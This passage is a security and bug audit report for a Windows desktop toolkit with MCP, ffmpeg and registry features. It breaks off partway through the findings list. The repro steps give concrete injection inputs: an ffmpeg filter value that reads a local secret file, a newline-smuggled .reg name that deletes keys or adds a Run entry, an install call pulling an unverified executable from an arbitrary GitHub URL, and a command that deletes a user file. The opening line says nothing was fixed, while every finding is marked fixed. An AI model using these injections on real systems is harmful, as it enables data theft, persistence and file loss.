# Kit full bug and security audit (Phase 6, part 6F)

Report only: nothing was fixed and the version stays **0.21.0**. The fixes come in 6G.
This is a second, from-scratch audit: ten reviewers read the code independently (without the earlier report), the tools were run again, and the findings were merged and re-ranked. It replaces the earlier report.

## Summary

| Severity | Count |
|---|---:|
| **Critical** | 1 |
| **High** | 17 |
| **Medium** | 85 |
| **Low** | 96 |
| **Total** | 199 (after merging 31 duplicate reports of the same problem; raw reports: 230) |

By area (area of the primary report):

| Area | Critical | High | Medium | Low | Total |
|---|---:|---:|---:|---:|---:|
| Rust core (commands, processes, files, clipboard) | 0 | 3 | 13 | 7 | 23 |
| Rust system tools (Windows tweaks, uninstall, eject, hosts/env, ports) | 0 | 4 | 6 | 7 | 17 |
| Rust storage, system info, engines, audio | 0 | 2 | 6 | 8 | 16 |
| Rust network, MCP transports, Tauri config, release workflow | 0 | 1 | 10 | 10 | 21 |
| Frontend libraries: AI, MCP, OAuth, updates, settings, secrets | 0 | 2 | 5 | 15 | 22 |
| Parsers and pure-logic libraries (fuzz pass) | 0 | 2 | 13 | 5 | 20 |
| File tools (ffmpeg/qpdf/7-Zip/ExifTool command building) | 1 | 0 | 13 | 16 | 30 |
| Shared components, settings, dialogs | 0 | 0 | 6 | 8 | 14 |
| Tool screens | 0 | 1 | 7 | 14 | 22 |
| Tests, scripts and the release process | 0 | 2 | 6 | 6 | 14 |

**Estimated effort for 6G** (S ≈ 1-2 h, M ≈ half a day, L ≈ 1-2 days, incl. a test per fix): Critical + High ≈ 6.0 working days, Medium ≈ 24.5, Low ≈ 20.7; all ≈ 51.2. A sensible 6G is Critical + High + the security-flavoured Medium findings.

### The ones that matter most

- **AUD-001** (Critical) MCP client can inject ffmpeg filter options through free-form "color" options and read any local file into the output
- **AUD-002** (High) Heavy synchronous commands run on the UI main thread and freeze the whole window
- **AUD-003** (High) `recycle` can delete permanently without any prompt (too-large items, long paths, relative paths)
- **AUD-004** (High) Clipboard history writes secrets to disk in plain text (password-manager flags ignored; MCP token copy gets captured)
- **AUD-005** (High) Env Vars: newline in a variable name injects arbitrary lines into the elevated .reg import
- **AUD-006** (High) uninstall_launch: quoted UninstallStrings never run (cmd /C quoting broken)
- **AUD-007** (High) eject_drive: forced dismount even when the volume lock fails, and any non-system letter is accepted
- **AUD-008** (High) Elevated helpers consume a predictable temp file in user-writable %TEMP% (TOCTOU across UAC)
- **AUD-009** (High) Engine install runs and activates a downloaded executable with no verification when no checksum is published; URL is not pinned to the engine's repo
- **AUD-010** (High) Storage Explorer silently drops most of the tree (depth-first node budget); treemap sizes don't add up and nothing says so
- **AUD-011** (High) Bundled engines (ffmpeg, qpdf, 7-Zip, RNNoise model) are fetched from "latest"/master URLs with no checksum or pin, then shipped in the installer
- **AUD-012** (High) Recorder deletes the only copy of a recording before checking whether the remux worked
- **AUD-013** (High) MCP "Always allow" is keyed on the client's self-reported name; the HTTP transport also inherits the previous client's name
- **AUD-014** (High) Data Converter silently changes numbers (JSON/YAML integers above 2^53, `1e400`, `-0`)
- **AUD-015** (High) SQL minifier treats a backslash as an escape in every dialect, which corrupts string literals
- **AUD-016** (High) Transcribe: "Record from the microphone" loses the recording state and never adds the file
- **AUD-017** (High) Generated passwords (text tool results) are written to the persisted MCP call log
- **AUD-018** (High) e2e "originals are never modified" check is vacuous

## Findings

Each finding: id, severity, title, where, what, repro, fix, effort. "also reported as" lists reviewer ids merged into it; "reviewer id" is the id in the reviewer's own numbering.

### AUD-001 | Critical | MCP client can inject ffmpeg filter options through free-form "color" options and read any local file into the output

- where: `app/src/lib/mcp/catalog.ts:195-211` (`color`/`text`/`time` options fall into the `default:` branch: any string up to 10 000 chars); sinks: `tools/media2.ts:108,110` (Watermark Video `fontcolor=${color}@…`), `tools/p2b.ts:31,224` (GIF to MP4 `color=c=${bg}`), `tools/p2b.ts:283` (Add Text to Video `fontcolor=`), `tools/p2b.ts:745` (Icon Maker favicon bg `color=c=…`), `imageadjust.ts:12` (Image Adjust `pad=…:color=${borderColor}`).
- what: the value is only `.replace("#","0x")`-ed and pasted into a `-filter_complex` string. `:` starts a new option, `,`/`;`/`[` start new filters/chains. An MCP client (or a prompt-injected agent) can append `textfile=<any path>` (later duplicate option wins) or a `movie=`/`amovie=`/`subtitles=` source, so the contents of files **outside the allowed folders** are rendered into the output video/image. Exfiltration chain stays inside MCP: run `watermark_video`, then `extract_text_images`/OCR on the result and the text comes back in the tool result `texts`. The first-run confirmation dialog shows tool and file count, not options.
- repro: `watermark_video` with `files:[allowed.mp4]`, `options:{kind:"text", text:"x", color:"red:textfile=C\\\\:/Users/me/secret.txt:x=10"}` (value after the app's own double escaping, i.e. what `filterPath()` produces). I ran the exact graph the app builds with this value (`fontcolor=red:textfile=C\\:/…/secret.txt:x=10@0.70:x=w-tw-10:…`) against ffmpeg 9.1: exit 0 and the first frame shows the text of `secret.txt` ("TOPSECRET-12345") burned in.
- fix: validate `color` options as `^#?[0-9a-fA-F]{6}([0-9a-fA-F]{2})?$` (plus named colours if wanted) both in `resolveOptions` (type `color`) and defensively inside one shared `hexColor()` used by all sinks (throw on mismatch; imageadjust.ts must use it too). Run an allow-list over every other text/color/time option that reaches a filtergraph.
- effort: S
- also reported as: LS-01, RN-01, TS-01, PA-01
- reviewer id: TL-01
- **Status: fixed in `045d812`**, test: mcp-fixes.test.ts (colour/time validation), audit-regress.test.ts

### AUD-002 | High | Heavy synchronous commands run on the UI main thread and freeze the whole window

- where: app/src-tauri/src/fsops.rs:13 (`move_path`), :127 (`recycle`), :170 (`recycle_bin_enabled`), :82 (`path_exists`); lib.rs:368 (`write_file`), :411 (`write_text`), :419 (`make_dir`), :488 (`unique_path`), :514 (`reveal`, spawns a thread and `join`s it), :526 (`open_path`); extra.rs:9 (`read_head`); clipboard.rs:416 (`clipboard_copy`, decodes a PNG), hotkey.rs:30 (`hotkey_set`)
- what: In Tauri 2 a command that is not `async` (and not `#[tauri::command(async)]`) runs on the main thread. These commands do blocking disk, network-share or shell work there. Examples: the cross-drive `fs::copy` fallback of `move_path` for a multi-GB file; `SHFileOperationW` on a big folder; `write_file` of a large buffer; `Path::exists` on an unreachable UNC path (tens of seconds); `reveal`, which blocks on Explorer/COM; `ShellExecuteW` showing a UAC or network dialog. While one runs, the window is "Not responding" and no events (progress, cancel buttons) are processed.
- repro: Organize Folder moving a 20 GB file to another drive, or recycling a 100k-file folder, or `path_exists("\\\\offline-nas\\share\\x")`. The window freezes for the whole duration.
- fix: Make every command that touches the disk or shell `async` with `spawn_blocking` (as `list_dir`, `read_file` and `hash_file` already do), or mark it `#[tauri::command(async)]`.
- effort: S
- also reported as: RM-03, RS-07
- reviewer id: RC-01
- **Status: fixed in `045d812`**, test: `#[tauri::command(async)]`/spawn_blocking in all Rust modules (not unit-testable; attribute change)

### AUD-003 | High | `recycle` can delete permanently without any prompt (too-large items, long paths, relative paths)

- where: app/src-tauri/src/fsops.rs:143-148 (flags `FOF_ALLOWUNDO | FOF_NOCONFIRMATION | FOF_NOERRORUI | FOF_SILENT`), :132
- what: `SHFileOperationW` with `FOF_ALLOWUNDO` only recycles when it can. When an item is bigger than the Recycle Bin quota, the path is longer than MAX_PATH, or the path is not fully qualified, the shell would normally ask "permanently delete?". `FOF_NOCONFIRMATION` suppresses that prompt and the item is deleted for good. `FOF_NOERRORUI | FOF_SILENT` hide it all. `recycle_bin_enabled()` only checks the NukeOnDelete/policy settings, not size or path length, and `recycle` never calls it. The command also never checks that paths are absolute. This breaks "nothing deleted permanently". [INFERENCE: documented shell behaviour, not run here.]
- repro: Recycle a file larger than the drive's Recycle Bin maximum size (or a path over 260 chars) from Find Duplicates. The file is gone and the call returns `Ok(1)`.
- fix: Use `IFileOperation` with `FOFX_RECYCLEONDELETE` (fails instead of deleting), or drop `FOF_NOCONFIRMATION` and add `FOF_WANTNUKEWARNING`, and treat a "would nuke" result as an error. Require absolute paths. Return the count of items actually recycled.
- effort: M
- also reported as: UB-01
- reviewer id: RC-02
- **Status: fixed in `045d812`**, test: fsops tests `recycle_rejects_unsafe_paths`, `recycle_refuses_relative_and_long_paths_and_leaves_the_file`

### AUD-004 | High | Clipboard history writes secrets to disk in plain text (password-manager flags ignored; MCP token copy gets captured)

- where: app/src-tauri/src/clipboard.rs:261-294 (`capture`), :99-121 (`read_text`); app/src/components/SettingsMcp.svelte:66,172,178 (`navigator.clipboard.writeText(token)`); app/src/lib/system.ts:101 (`clipboardCopyText` is defined but nothing calls it)
- what: When history is on, `capture()` stores every clipboard change in `%APPDATA%\Kit\clipboard\history.json` (text) or as PNG files. It never checks the Windows opt-out formats (`ExcludeClipboardContentFromMonitorProcessing`, `CanIncludeInClipboardHistory`, `CanUploadToCloudClipboard`, `Clipboard Viewer Ignore`) that password managers set. The "own write" skip (`mark_own_write`) only applies to `clipboard_copy*`. The Settings → MCP "Copy token", "Copy HTTP config (contains the token)" and the generated client configs are written with `navigator.clipboard`, so with history on they are saved in plain text as well. This breaks "secrets never in clipboard history".
- repro: Enable Clipboard History, copy a password from KeePass or Bitwarden (or click "Copy" next to the MCP token). `history.json` now contains it.
- fix: In `capture()`, skip when `IsClipboardFormatAvailable(RegisterClipboardFormatW(...))` is true for those formats. Route Kit's own secret copies through a Rust command that sets `ExcludeClipboardContentFromMonitorProcessing` (and use `skip_next`). Offer a per-source (`source` exe) ignore list.
- effort: M
- also reported as: RN-08, UA-02, UB-11
- reviewer id: RC-03
- **Status: fixed in `045d812`**, test: clipboard tests `opt_out_markers_are_honoured`, `private_write_sets_opt_out_formats_and_plain_write_does_not`

### AUD-005 | High | Env Vars: newline in a variable name injects arbitrary lines into the elevated .reg import

- where: app/src-tauri/src/envvars.rs:73-79 (validate), 83-86 + 97-118 (reg_escape/build_reg), imp::apply_elevated; app/src/lib/envvars.ts:146-185 (parseImport, validName)
- what: `validate` (Rust) and `parseImport`/`validName` (TS) only reject `=` and NUL in names. `reg_escape` only escapes `\` and `"`. A name containing `\r\n` is written verbatim into the .reg text, so the rest of the name becomes new .reg lines. For the System scope without elevation, the file is imported by an elevated `reg.exe import`, so a name like `"\r\n[-HKEY_LOCAL_MACHINE\SOFTWARE\Some\Key]\r\n"` deletes a registry key. A name like `"\r\n[HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Run]\r\n"Evil` plus a value of `calc.exe` creates a Run entry. The UAC prompt only names reg.exe. Inputs that reach this: an imported JSON export (file from outside), a tampered backup in %APPDATA%\Kit\env-backups (restore path via `diff_changes`), or pasted names. [INFERENCE] reg.exe tolerates the one malformed first line (`"` + prefix) that remains, as regedit import normally skips unparsable lines; the delete/`[-key]` form needs no valid first line beyond that.
- repro: save a JSON export with `{"system":[{"name":"X\r\n[-HKEY_LOCAL_MACHINE\\SOFTWARE\\KitProbe]\r\nY","value":"1"}]}`, Import JSON, Apply, accept UAC. Use a throwaway key, not a real one.
- fix: In `validate` (and parseImport/validName) reject control characters (`\r`, `\n`, any char < 0x20) in names, and cap name length (16,383). Better: build the .reg with names as hex data, or apply changes without .reg text.
- effort: S
- reviewer id: RS-01
- **Status: fixed in `045d812`**, test: `envvars` tests + fix-system.test.ts

### AUD-006 | High | uninstall_launch: quoted UninstallStrings never run (cmd /C quoting broken)

- where: app/src-tauri/src/system.rs:1798-1802
- what: `Command::new("cmd").arg("/C").arg(format!("\"{cmd}\""))` uses std's non-raw quoting. The argument contains spaces and `"`, so std wraps it in quotes and escapes inner quotes as `\"`. cmd.exe does not understand `\"`, so it parses a wrong path. Almost every UninstallString is quoted (`"C:\Program Files\App\unins000.exe" /SILENT`). `spawn()` still succeeds, so the UI reports success while nothing runs (or an error flashes in a console window). Simulated with node's escaping, which is the same MS-CRT rule: `cmd /C "\"\"C:\…\a b\u.bat\" /S\""` exits 1 ("network path not found"), while the raw form `cmd /C ""C:\…\a b\u.bat" /S"` ran the script. Only the std quoting rule is assumed, not run in Rust.
- repro: Uninstall App, pick any app whose UninstallString starts with a quoted path containing spaces; the uninstaller does not start.
- fix: Use `CommandExt::raw_arg` for the whole `/C "..."` string, or avoid cmd and call ShellExecuteExW (`open`) on the parsed command. Also hide the console (CREATE_NO_WINDOW) and wait briefly for an immediate failure.
- effort: S
- reviewer id: RS-02
- **Status: fixed in `045d812`**, test: system test `quoted_uninstall_string_runs`

### AUD-007 | High | eject_drive: forced dismount even when the volume lock fails, and any non-system letter is accepted

- where: app/src-tauri/src/system.rs:1632-1651 (flush_and_dismount_volume), 1654-1692 (eject_drive); app/src/components/tools/system/EjectTool.svelte:29-60
- what: `FSCTL_LOCK_VOLUME` fails when files are open, but its result is ignored and `FSCTL_DISMOUNT_VOLUME` runs anyway. A forced dismount invalidates open handles, so unsaved or in-flight writes of programs using the drive are lost, instead of Windows vetoing the eject. Also, `eject_drive` never checks the letter against `list_external_drives`, so IPC can dismount any non-system fixed volume (e.g. D:). The letter is only `chars().next()` of the input, with no A-Z check. `ejectAll` in the UI has no confirmation.
- repro: open a file for writing on a USB stick (e.g. copy a large file), click Eject. The volume is dismounted under the copy.
- fix: If LOCK fails return an "in use" error and do not dismount. Reject letters that are not in `list_external_drives()` and are not `A-Z`. Add a confirm to Eject all.
- effort: S
- reviewer id: RS-03
- **Status: fixed in `045d812`**, test: system test `eject_accepts_only_listed_drives`

### AUD-008 | High | Elevated helpers consume a predictable temp file in user-writable %TEMP% (TOCTOU across UAC)

- where: app/src-tauri/src/envvars.rs (apply_elevated: `kit-env-<ms>.reg`), app/src-tauri/src/hostsfile.rs:177-190 (elevated_write: `kit-hosts-<ms>.tmp`), app/src-tauri/src/system.rs:70-107 (run_elevated waits on the UAC prompt)
- what: The file is written non-elevated, then imported/copied by an elevated process after the UAC prompt. The name is predictable (ms timestamp) and the file stays user-writable for as long as the prompt is open. Any same-user process can replace the content in that window. For env vars that means arbitrary HKLM writes as admin (UAC boundary bypass). For hosts it means arbitrary hosts content.
- repro: a same-user process watches `%TEMP%\kit-env-*.reg`, overwrites it while the UAC dialog is shown, and the user clicks Yes.
- fix: Create the file with an exclusive random name (create_new) and an ACL granting only the current user and SYSTEM/Administrators. Better, have the elevated step receive the payload itself (e.g. Kit re-launched elevated with the data over a pipe, or `reg add` per value with args). At minimum verify the content hash inside the elevated command.
- effort: M
- reviewer id: RS-04
- **Status: fixed in `045d812`**, test: system test `staged_file_is_random_locked_and_cleaned_up` (real UAC flow not run)

### AUD-009 | High | Engine install runs and activates a downloaded executable with no verification when no checksum is published; URL is not pinned to the engine's repo

- where: src/lib/engineupdate.ts:114-209 (every `sha256` is `string | null`); app/src-tauri/src/engines.rs:340-352 (`sha256: Option<String>`), :588-593 (verify only `if let Some(want)`), :69-77 / `update_url_ok` (host-only allow-list)
- what: The hash comes from the GitHub asset `digest` field or a checksum file. qpdf and 7-Zip use only `digestOf(asset)`. yt-dlp, FFmpeg and ExifTool fall back to `null` when the checksums file is missing, not HTTP 200, or doesn't list the file. `engine_install` then downloads, unpacks, **executes** the binary (smoke test, `read_version`) and `engine_activate` makes it the engine every tool runs. The "verifies the SHA-256 the source publishes (if any)" contract fails open. ExifTool is fetched from `sourceforge.net/.../download`, which redirects to third-party mirrors (`*.dl.sourceforge.net`). Redirect targets are never re-checked, so the mirror operator is trusted whenever `checksums.txt` lacks the entry. Even with a hash, it comes from the same publisher channel, so it only catches corruption or mirror tampering, not a compromised release. The backend accepts any `github.com/<any-owner>/<any-repo>/...` or sourceforge URL, and the label `version` and `expect` are free text from the webview. Anything able to call the command (for example a compromised webview) can install any binary from any GitHub user's release without a hash. No Authenticode or signature check and no downgrade check exist in the backend either.
- repro: Make `checksums.txt` on exiftool.org omit the zip name, or serve a non-200. `fetchLatest` returns `sha256: null`, `engine_install` proceeds, and the zip (from any mirror) runs as ExifTool. Or `invoke("engine_install", {args:{id:"yt-dlp",version:"9",url:"https://github.com/someone/x/releases/download/v1/yt-dlp.exe",sha256:null,archive:"exe",expect:null}})`.
- fix: Fail closed. Refuse `engine_install` when `sha256` is `None`, and make the frontend surface "no published checksum, not installing". Pin allowed URL prefixes per engine in `Spec` (e.g. `github.com/yt-dlp/yt-dlp/releases/download/`). Verify the Authenticode signature of the main exe (WinVerifyTrust) where the vendor signs. Re-validate the final redirect host. Reject versions lower than the active one.
- effort: M
- also reported as: LS-07
- reviewer id: RM-01
- **Status: fixed in `045d812`**, test: engines tests `install_policy_fails_closed`, `redirect_targets_use_the_host_policy`, fix-engines.test.ts Follow-up: the "install anyway" flag was sent as `allowUnverified` but Rust reads `allow_unverified`, so confirmed installs were still refused; fixed in the 0.22.0 release commit, Rust test `install_args_read_allow_unverified`

### AUD-010 | High | Storage Explorer silently drops most of the tree (depth-first node budget); treemap sizes don't add up and nothing says so

- where: app/src-tauri/src/storage.rs:215-232 (`build_tree`), :107 (`max_nodes` default 60k, UI passes 60000: StorageTool.svelte:48); unit test storage.rs `tree_sizes_and_order` shows the behaviour (budget 2 → one child, one grandchild)
- what: `build_tree` walks depth-first, decrementing a shared budget per node. The largest child (sorted first) is expanded completely before its siblings. Once the budget reaches 0 the loop `break`s and the remaining siblings **are not emitted at all**, not even as leaf nodes with their size. On `C:\` the biggest folder (`Windows`, `Users`) usually holds well over 60k entries, so the root shows one or two folders. `StorageResult` has no `truncated` flag and the UI shows "N items" and a treemap whose rectangles are a fraction of `current.size`. Deletion decisions are made from this view.
- repro: Scan a drive with more than 60,000 files whose biggest folder alone has more than 60,000 entries. The root treemap lists only that folder (and sometimes none of the others). The sum of the displayed children is far below the root size.
- fix: Build the tree breadth-first (or per-level budget). Always emit every child of an expanded directory, and collapse the deepest/smallest subtrees (children empty, size kept). Add `truncated`/`omitted_nodes` to `StorageResult` and show it. Alternative: lazy per-folder drill-down from the cached `NodeRec`s.
- effort: M
- reviewer id: RM-02
- **Status: fixed in `045d812`**, test: storage tests `small_budget_keeps_all_siblings_and_sizes_add_up`, `overflow_is_folded_into_a_more_items_node`

### AUD-011 | High | Bundled engines (ffmpeg, qpdf, 7-Zip, RNNoise model) are fetched from "latest"/master URLs with no checksum or pin, then shipped in the installer

- where: app/scripts/fetch-engines.sh:9-24, :36; .github/workflows/release.yml:41-46
- what: Only ExifTool is verified (sha256). The rest are not.
  - ffmpeg comes from BtbN's rolling `latest` release. qpdf and 7-Zip use `releases/latest` through the GitHub API plus `grep`. `7zr.exe` comes from 7-zip.org. The RNNoise model comes from the `master` branch of a third-party repo.
  - `curl -sSL` has no `-f`, so an HTTP error page (404/rate-limit) is saved as the binary or model. For the `.rnnn` file nothing fails, and a text file is shipped as the model. For the zips, `unzip` fails later.
  - The executables go into the signed-off release for every user, and Kit runs them with the user's files.
  - A compromised or replaced upstream asset, or a MITM on the runner, becomes arbitrary code execution on all installs. Builds are also not reproducible.
- repro: Read the script. Nothing compares a hash for ffmpeg, qpdf, 7-Zip or `sh.rnnn`.
- fix: Pin exact versions and URLs, store expected SHA-256 values in the repo (or verify against the publisher's signed checksum file) and fail the build on mismatch. Use `curl -fsSL --retry`. Pin the RNNoise model to a commit hash.
- effort: M
- also reported as: TS-06
- reviewer id: RN-02
- **Status: fixed in `045d812`**, test: fix-engines.test.ts (stubbed curl, tampered download fails closed)

### AUD-012 | High | Recorder deletes the only copy of a recording before checking whether the remux worked

- where: app/src/lib/recorder.svelte.ts:36-47 (`finish`)
- what: `finish()` runs ffmpeg `-c copy tmp → out`, then runs `await removeFile(tmp)` and only afterwards looks at `r.code` and `fileSize(out)`. If the remux fails (disk full, output folder not writable or locked, bad path, antivirus lock), the raw MKV is already deleted. The user gets "The recording could not be saved" and the recording is gone. An audio recording or long screen capture is typically unrepeatable.
- repro: Start a recording, make the output folder read-only or fill the disk, stop the recording. The temp file is deleted anyway.
- fix: Delete `tmp` only when `r.code === 0 && fileSize(out) > 0`. Otherwise keep it and tell the user the path (or move it to the output folder).
- effort: S
- reviewer id: LS-02
- **Status: fixed in `045d812`**, test: fix-parsers.test.ts (`remuxSucceeded`)

### AUD-013 | High | MCP "Always allow" is keyed on the client's self-reported name; the HTTP transport also inherits the previous client's name

- where: app/src/lib/mcp/server.ts:69-76 (`open`), 183-190 (`setClient`/`httpClient`), 229-238 (`confirm`); app/src/lib/mcp/runtime.svelte.ts:92-95 (`remember`); app/src/lib/mcp/settings.ts (`clients`)
- what: Trust is `settings.mcp.clients[name].always` where `name` is whatever the client sends in `clientInfo.name`, truncated to 80 characters. (1) Any process that can reach the pipe or HTTP endpoint can claim the name of an "Always" client and skip the prompt. (2) `McpServer.open()` gives every new HTTP connection `this.httpClient`, the name of the last client that identified itself. A second HTTP client that skips `initialize`/`_meta.clientInfo` and calls `tools/call` straight away runs under the previous client's name and its Always status. `tools/call` is also allowed without any handshake. (3) Clients that send no info are called "Unknown client" (pipe) or "HTTP client", and "Always" for those names then covers every anonymous client. Only the file-count batch limit applies after "Always".
- repro: Approve "Always" for client "Claude Desktop" over HTTP. From another HTTP client (it has the token) send `tools/call` for any tool without `initialize`: it runs without a prompt, listed as "Claude Desktop" in the log.
- fix: Do not persist "Always" for names that are not authenticated. Key it on something the client cannot choose (per-client token or process identity from the pipe) or at least refuse "Always" for "Unknown client"/"HTTP client". Make `httpClient` per connection, not global, and require a handshake before `tools/call`.
- effort: M
- also reported as: TS-02, RN-13, UA-03, LS-05
- reviewer id: LS-04
- **Status: fixed** (first attempt in `045d812` kept a saved name-only approval and was wrong; corrected in the commit after it). "Always" is now scoped to the live connection (`ClientInfo.trusted`): never saved, never inherited by name, offered only to named pipe clients; saved name-only approvals are dropped on load. Test: `mcp-fixes.test.ts` "'always' lasts for the live connection only; a second connection with the same name is asked again" and "saved name-only approvals are ignored"

### AUD-014 | High | Data Converter silently changes numbers (JSON/YAML integers above 2^53, `1e400`, `-0`)

- where: app/src/lib/dataconv.ts:215-221 (`parseData` JSON uses `JSON.parse`), :283-291 (`serializeData` JSON/YAML), :230-246 (`normalize`)
- what: values go through JS doubles and are written back without any notice. 64-bit IDs (snowflakes, database ids), `12345678901234567890` becomes `12345678901234567000` (YAML) or `1.2345678901234568e+29` (JSON). `1e400` becomes `null`, `-0` becomes `0`. Pure JSON to JSON "format" is affected too, and YAML `9223372036854775807` becomes `9223372036854776000`. `codefmt.compactJson` already avoids this and documents why, so the project knows about the problem.
- repro:
  ```js
  import { convertData } from "file:///C:/path/to/toolkit/app/src/lib/dataconv.ts";
  console.log(convertData('{"id":12345678901234567890,"n":1e400,"z":-0}',"json","json").out);   // id -> 1.2345678901234567e+19, n -> null, z -> 0
  console.log(convertData('{"id":12345678901234567890}',"json","yaml").out);                    // id: 12345678901234567000
  ```
- fix: for JSON input use a lossless parse (`JSON.parse` reviver with `context.source`, or the `yaml` lib's `intAsBigInt`, or `json-bigint`), keep unsafe integers as BigInt or strings, and on any lossy value show a warning in `ConvResult` (for example `warnings: string[]`). Same for XML→JSON number coercion (PA-12).
- effort: M
- also reported as: TS-04, UB-10
- reviewer id: PA-02
- **Status: fixed in `045d812`**, test: fix-parsers.test.ts, audit-regress.test.ts

### AUD-015 | High | SQL minifier treats a backslash as an escape in every dialect, which corrupts string literals

- where: app/src/lib/codefmt.ts:405-416 (`minifySql`, string scanner)
- what: a string such as `'C:\'` is read as "escaped quote", the literal runs on to the next quote, and every later quote flips meaning. Code and string are swapped, so whitespace inside a real string literal is collapsed. The text of literals changes silently. This is only correct for MySQL; `minifyCode(code, lang)` has no dialect, so Postgres, SQLite and T-SQL scripts (Windows paths) are damaged. Also, `/*! … */` and `/*+ … */` (MySQL conditional comments and optimizer hints) are removed as ordinary comments, so a mysqldump header such as `/*!40101 SET NAMES utf8 */;` disappears and the script changes meaning.
- repro:
  ```js
  import { minifySql } from "file:///C:/path/to/toolkit/app/src/lib/codefmt.ts";
  console.log(minifySql("SELECT 'C:\\' , 'a   b'  FROM t"));   // SELECT 'C:\' , 'a b'  FROM t   (the 3 spaces inside 'a   b' became 1)
  console.log(minifySql("/*!40101 SET NAMES utf8 */; SELECT /*+ INDEX(t i) */ 1")); // ;SELECT 1
  ```
- fix: pass the dialect and treat backslash as an escape only for MySQL/MariaDB (and for Postgres `E'…'` strings). Keep `/*!` and `/*+` comments. Add a test with `'C:\'`.
- effort: S
- reviewer id: PA-03
- **Status: fixed in `045d812`**, test: fix-parsers.test.ts, audit-regress.test.ts

### AUD-016 | High | Transcribe: "Record from the microphone" loses the recording state and never adds the file

- where: app/src/components/tools/ai/TranscribeTool.svelte:105-118 (`startRec` and the `$effect` at 110); app/src/lib/recorder.svelte.ts:101-113
- what: `startRec` sets `recording = true` and calls `startAudioRecording`. That function only sets `rec.status = "recording"` after `await uniquePath(await tempDir(), …)` (two IPC round-trips). The `$effect` (`if (recording && rec.status === "idle")`) runs in the microtask right after the click, before those IPC calls return. `[INFERENCE]` on timing. It sees `idle`, sets `recording = false` and reads `rec.lastOutput`, which `startAudioRecording` has already cleared to `""`, so it adds nothing.
  - The microphone is live but the tool panel shows the "idle" branch with "Another recording is running. Stop it first." and no Stop button in the tool.
  - When the user stops it via the global recorder button, nothing is queued for transcription, because `recording` is already false.
- repro: Transcribe → "Record from the microphone" → Start recording. Panel flips back to the idle form while the mic stays open. Stop via the global control. No file appears in the list.
- fix: Set `recording = true` only after `startAudioRecording` has set `rec.status` (for example `rec.status !== "idle"` as a second condition, or a local `started` flag set once status leaves idle). Better: have the recorder store expose a promise or event `onFinished(path)` and use that instead of watching `idle`.
- effort: S
- reviewer id: UB-02
- **Status: fixed in `045d812`**, test: fix-parsers.test.ts (`watchRecording`); microphone flow itself not exercised in the app

### AUD-017 | High | Generated passwords (text tool results) are written to the persisted MCP call log

- where: app/scripts/unit/audit-regress.test.ts:36-45 (LN-1, XFAIL); app/scripts/mcp-test.mjs:263-267 only checks the `pw` option, not tool output
- what: verified by running the test: calling `password_generator` over MCP leaves the generated password inside the log entries (the log is also stored in `localStorage kit.mcp.log.v1`). Violates "secrets never in settings/logs". The e2e check "passwords never reach the log" only covers input options, which is why the gap passed.
- repro: MCP `tools/call password_generator {length:24}`, then read the MCP log / localStorage.
- fix: log only the metadata of text results (length, tool), not the text; add a live test for output text.
- effort: S
- also reported as: LS-06, RN-07, UA-14
- reviewer id: TS-03
- **Status: fixed in `045d812`**, test: mcp-fixes.test.ts

### AUD-018 | High | e2e "originals are never modified" check is vacuous

- where: app/scripts/e2e.mjs:~293 (`for (const f of files) assert(statSync(fx(f)).size > 0, "fixture changed");`)
- what: the core rule "originals never modified" is only asserted as "the fixture is not empty". A tool that rewrites, truncates to 1 byte, strips metadata in place or re-encodes the input passes. e2e computes a SHA-256 for only two round-trip cases (split/join, encrypt) and never for inputs. The same is true of mcp-test (one sha for one file) and every other `*-test.mjs` except bulk-metadata/changes.
- repro: make any tool write its output over `test/fixtures/<input>` with the same content size class; e2e stays green.
- fix: hash (or size+mtime) all input fixtures before the run and compare after every case; fail with the tool id.
- effort: S
- reviewer id: TS-05
- **Status: fixed in `045d812`**, test: e2e.mjs now hashes inputs (script not run)

### AUD-019 | Medium | `open_path` rejects URLs, so the "OpenStreetMap" buttons never work; it also launches any existing file type

- where: app/src-tauri/src/lib.rs:526-531; callers app/src/components/tools/ExifViewerTool.svelte:101, MetadataTool.svelte:290 (pass `https://www.openstreetmap.org/...`)
- what: `open_path` returns `"{path} no longer exists"` for anything that is not an existing file system path, so the GPS map buttons always show a toast like "https://www.openstreetmap.org/?mlat=… no longer exists". The other direction: for existing paths it does `ShellExecuteW("open")`, which runs `.exe`, `.bat`, `.js`, `.hta`, `.lnk` and `.msi` files without any check. Callers such as Storage Analyzer (`n.path`) and the job "Open" button can therefore start an executable that sits in a scanned folder.
- repro: Metadata viewer on a geotagged photo → "OpenStreetMap (online)". Error toast.
- fix: Add a separate `open_url` command for `http(s)` only (`ai_open` exists), and have the map buttons use it. In `open_path`, refuse executable and script extensions (or use `SEE_MASK_NOASYNC` with `runas` blocked), and use `ShellExecuteExW` with an owner window.
- effort: S
- also reported as: UB-05
- reviewer id: RC-04
- **Status: fixed (6G, Medium round)**, test/notes: rustfs.test.ts; Rust `open_url_accepts_only_web_addresses`, `open_path_refuses_runnable_files`

### AUD-020 | Medium | `remove_file` permanently deletes any file on disk and swallows every error

- where: app/src-tauri/src/lib.rs:439-459
- what: Folders are restricted to `%TEMP%\kit-tools`, but the file branch is `std::fs::remove_file(p)` for any path (no recycle, no restriction), and the result is discarded (`let _ =`), so it returns `Ok` even if the file was not deleted. The command exists to clean temp files, but any webview script, or any UI bug that passes an output or original path, loses the user's file for good. A failed delete of a temp copy of the user's image (the code in imaging.ts:37 relies on it) is silent.
- repro: `invoke("remove_file", {path: "C:\\Users\\me\\Documents\\a.docx"})` deletes it. `remove_file` on a locked temp file returns `Ok`.
- fix: Only allow files under the kit temp folder (same lexical check as folders, and canonicalised), or route other paths to `recycle`. Return the real error when the file exists and could not be removed.
- effort: S
- reviewer id: RC-05
- **Status: fixed (6G, Medium round)**, test/notes: Rust `remove_file_never_hard_deletes_outside_the_kit_temp_folder`

### AUD-021 | Medium | Writers overwrite existing files silently and non-atomically (originals-never-modified depends entirely on the UI)

- where: lib.rs:368-382 (`write_file`), :411-416 (`write_text`); fsops.rs:44-79 (`append_file`, append mode accepts any existing path); extra.rs:44 and :68 (`split_file`: `File::create` per part; `join_files`: `File::create(&out)` before the parts are opened); native.rs:270 (`strip_metadata` `fs::write(output)`), :281 (`optimize_png`), pdfimg.rs:144 (`doc.save`), :249 (`extract_pdf_images`: fixed names `page001-image01.jpg`); tts.rs:114 (`tokio::fs::write(&out)`)
